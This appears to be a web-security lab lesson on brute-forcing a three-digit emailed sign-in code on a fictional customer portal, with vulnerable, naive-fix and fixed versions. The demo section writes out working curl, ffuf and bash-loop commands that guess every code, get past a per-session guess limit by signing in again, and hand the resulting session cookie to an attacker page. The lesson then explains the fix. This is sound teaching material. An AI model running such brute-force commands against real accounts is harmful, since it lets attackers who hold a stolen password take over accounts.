---
id: mfa-code-brute-force
category: A07
vulnerability: MFA code brute force
title: Guessing the emailed sign-in code
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 100
cwe: CWE-307
severity: 3
severity_reason: Guesses the sign-in code for an account whose password is known
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Multifactor_Authentication_Cheat_Sheet.html
source: portal/src/variants/mfa-code-brute-force
---

## What

Nordvik added a second step to the customer portal's sign-in: after the password, the portal emails
a code, and only the code opens the invoices. A stolen password alone should no longer be enough.

The attacker has Erik's password from the phishing lesson (A01, the open redirect), but not his
mailbox. She doesn't need it. The code has three digits and nothing counts the guesses, so one
pending sign-in can try all thousand codes. A second factor is only as strong as the number of
guesses it allows.

## Demo

**1. Vulnerable.** In the Victim pane, sign in as Erik. His username:

```victim
erik.lund
```

and his password:

```victim
lingonberry-2021
```

"Check your email: Enter the 3-digit code we emailed to e•••@nordvik.example." Try any code: "That
code is wrong.", and the form is back for the next try. Now the attacker, with the same password,
from the attacker box. Sign in and keep the cookie:

```attacker-terminal
curl -s -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/mfa-code-brute-force/vulnerable/login -d customer=erik.lund -d secret=lingonberry-2021
```

`303 -> …/login/code`: the password was right, and the session waits for the code. ffuf posts every
code from `000` to `999` on that session, four at a time, and prints the one that answers with a
redirect (`-mc 303`), which only the right code gets:

```attacker-terminal
ffuf -s -t 4 -w /opt/wordlists/codes-3.txt -u http://portal:3000/v/mfa-code-brute-force/vulnerable/login/code -X POST -H 'Content-Type: application/x-www-form-urlencoded' -H "Cookie: nordvik_portal_session=$(awk '$6=="nordvik_portal_session"{print $7}' ~/vulnerable.jar)" -d 'code=FUZZ' -mc 303
```

One code, found in seconds. The session in the jar is now signed in. Hand it to the attacker's page
and open it in the Victim pane, the attacker's own browser:

```attacker-terminal
/opt/tools/jar-cookie.py ~/vulnerable.jar nordvik_portal_session | /opt/tools/use-cookie.py mfa-code-brute-force/vulnerable
```

```attacker-web
phish/use-cookie-mfa-code-brute-force
```

`Welcome back, erik.lund`: Erik's invoices, with no code of his. Erik got an email with a code he never
asked for, and that is all.

**2. Naive fix.** Switch to *Naive fix* (press `2`). Sign in as Erik in the Victim pane again and
enter five wrong codes: the fifth gets "Too many wrong codes. Sign in again." and no form. The
attacker signs in:

```attacker-terminal
curl -s -c ~/naive.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/mfa-code-brute-force/naive/login -d customer=erik.lund -d secret=lingonberry-2021
```

and runs the same ffuf:

```attacker-terminal
ffuf -s -t 4 -w /opt/wordlists/codes-3.txt -u http://portal:3000/v/mfa-code-brute-force/naive/login/code -X POST -H 'Content-Type: application/x-www-form-urlencoded' -H "Cookie: nordvik_portal_session=$(awk '$6=="nordvik_portal_session"{print $7}' ~/naive.jar)" -d 'code=FUZZ' -mc 303
```

Nothing: after five guesses the sign-in is gone, and the other 995 go nowhere. But each sign-in
mails Erik the same code again ("so a late email still works"), so the attacker signs in again
every five guesses. Two hundred sign-ins cover all thousand codes:

```attacker-terminal
i=0; for c in $(seq -w 000 999); do [ $((i % 5)) = 0 ] && curl -s -c ~/naive.jar -o /dev/null -X POST http://portal:3000/v/mfa-code-brute-force/naive/login -d customer=erik.lund -d secret=lingonberry-2021; i=$((i+1)); curl -s -b ~/naive.jar -o /dev/null -w "%{http_code} $c\n" -X POST http://portal:3000/v/mfa-code-brute-force/naive/login/code -d code=$c | grep '^303' && break; done
```

`303 …`: the code, and the jar's session is signed in. The same two steps:

```attacker-terminal
/opt/tools/jar-cookie.py ~/naive.jar nordvik_portal_session | /opt/tools/use-cookie.py mfa-code-brute-force/naive
```

```attacker-web
phish/use-cookie-mfa-code-brute-force
```

`Welcome back, erik.lund`. The limit was per sign-in, and signing in is free.

**3. Fixed.** Switch to *Fixed* (press `3`). In the Victim pane Erik's code now has six digits. The
attacker signs in:

```attacker-terminal
curl -s -c ~/fixed.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/mfa-code-brute-force/fixed/login -d customer=erik.lund -d secret=lingonberry-2021
```

ffuf finds nothing (no three-digit word is a six-digit code, and the first five guesses use the code
up):

```attacker-terminal
ffuf -s -t 4 -w /opt/wordlists/codes-3.txt -u http://portal:3000/v/mfa-code-brute-force/fixed/login/code -X POST -H 'Content-Type: application/x-www-form-urlencoded' -H "Cookie: nordvik_portal_session=$(awk '$6=="nordvik_portal_session"{print $7}' ~/fixed.jar)" -d 'code=FUZZ' -mc 303
```

The jar's session is still waiting for a code. Hand it to the attacker's page and open it in the Victim
pane:

```attacker-terminal
/opt/tools/jar-cookie.py ~/fixed.jar nordvik_portal_session | /opt/tools/use-cookie.py mfa-code-brute-force/fixed
```

```attacker-web
phish/use-cookie-mfa-code-brute-force
```

The portal sends the session back to the sign-in page: the five guesses used the code up, and the session
never got past it. The sign-in loop finds nothing either:

```attacker-terminal
i=0; for c in $(seq -w 000 999); do [ $((i % 5)) = 0 ] && curl -s -c ~/fixed.jar -o /dev/null -X POST http://portal:3000/v/mfa-code-brute-force/fixed/login -d customer=erik.lund -d secret=lingonberry-2021; i=$((i+1)); curl -s -b ~/fixed.jar -o /dev/null -w "%{http_code} $c\n" -X POST http://portal:3000/v/mfa-code-brute-force/fixed/login/code -d code=$c | grep '^303' && break; done
```

Every sign-in gets a new code, and after the third in 15 minutes there are no more. The loop sends
its sign-ins to `/dev/null`, so the refusal is silent here; sign in as Erik in the Victim pane now to
see it: "Too many sign-in attempts. Try again in 15 minutes." Fifteen guesses per quarter hour against a
million codes.

## Why

`vulnerable.ts` compares the code and nothing else:

```ts
if (live && live.code === ctx.code && (await useCode(deps, live.id))) return ctx.done();
ctx.refuse(WRONG);
```

- A wrong code costs one request and changes nothing: the same pending sign-in takes the next guess.
  Three digits are a thousand guesses, a few seconds for ffuf.
- The code is emailed to the right person and is random (`randomInt`). That doesn't help when the
  attacker can simply try them all.

The naive fix counts, but per sign-in, and keeps the code:

```ts
const live = await liveCode(deps, user.id);
if (live) await mailCode(deps, user, live.code);
const n = (tries.get(ctx.token) ?? 0) + 1;
```

- The count lives on the pending session (`tries` keyed by its token), so a new sign-in starts at
  zero. The attacker has the password, so a new sign-in costs her one request.
- The code stays the same for its ten minutes, so the guesses of every sign-in add up against one
  code: five per sign-in, two hundred sign-ins, all thousand codes.

## Fix

`fixed.ts` counts the guesses on the code itself, in the statement that reads it:

```ts
const CHECK_SQL = `UPDATE mfa_codes SET attempts = attempts + 1
 WHERE id = (SELECT id FROM mfa_codes WHERE scope = $1 AND customer_id = $2 AND used_at IS NULL
               AND created_at > now() - interval '${MFA_MINUTES} minutes' ORDER BY id DESC LIMIT 1)
   AND attempts < ${ATTEMPTS}
RETURNING id, code`;
if (same(row.code, ctx.code) && (await useCode(deps, row.id))) return ctx.done();
```

- **A new code per sign-in.** Signing in again doesn't continue the old search; it starts over
  against a new code.
- **A limit per code.** Five guesses, counted in the same `UPDATE … RETURNING` that reads the code,
  so ten parallel guesses get five checks, not ten. The sixth guess, right or wrong, gets "Too many
  wrong codes. Sign in again."; a right code is used up at once. The compare uses `timingSafeEqual`.
- **A limit per account.** At most three codes per customer in 15 minutes (`issueCappedCode` in the
  shared `mfa.ts` counts them under a transaction lock, so parallel sign-ins can't slip past it). Only the right password issues a code,
  so strangers can't lock Erik out; whoever has his password gets fifteen guesses per quarter hour.
- **Then six digits.** The lab's Vulnerable and Naive codes have three digits so the demo stays at a
  thousand requests; six digits alone would only make the same attack a thousand times slower, and the
  limits are what make it hopeless.
- **What the limits cost.** A used or expired code gets the same "Too many wrong codes. Sign in
  again." as five wrong guesses: the one `UPDATE` can't tell them apart, and signing in again is the
  answer to all three. Only the newest code counts, so a code from an older email is "wrong" and
  spends a guess. And Erik's own fourth sign-in within 15 minutes is refused: anyone with his
  password can use up his three codes, but no stranger can. A real portal would tell him and ask
  for a new password.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A one-time code is a short secret: its strength is the number of guesses it allows, not the
  number of digits alone.
- Count wrong guesses on the code and on the account, atomically, not on the session or the
  request, which the attacker can renew for free.
- A new code per sign-in, used once, short-lived; and treat many failed codes as a sign the password
  is known (tell the customer, ask for a new password).
- Weakness: [CWE-307: Improper Restriction of Excessive Authentication Attempts](https://cwe.mitre.org/data/definitions/307.html).
- Further reading: the [OWASP Multifactor Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Multifactor_Authentication_Cheat_Sheet.html).
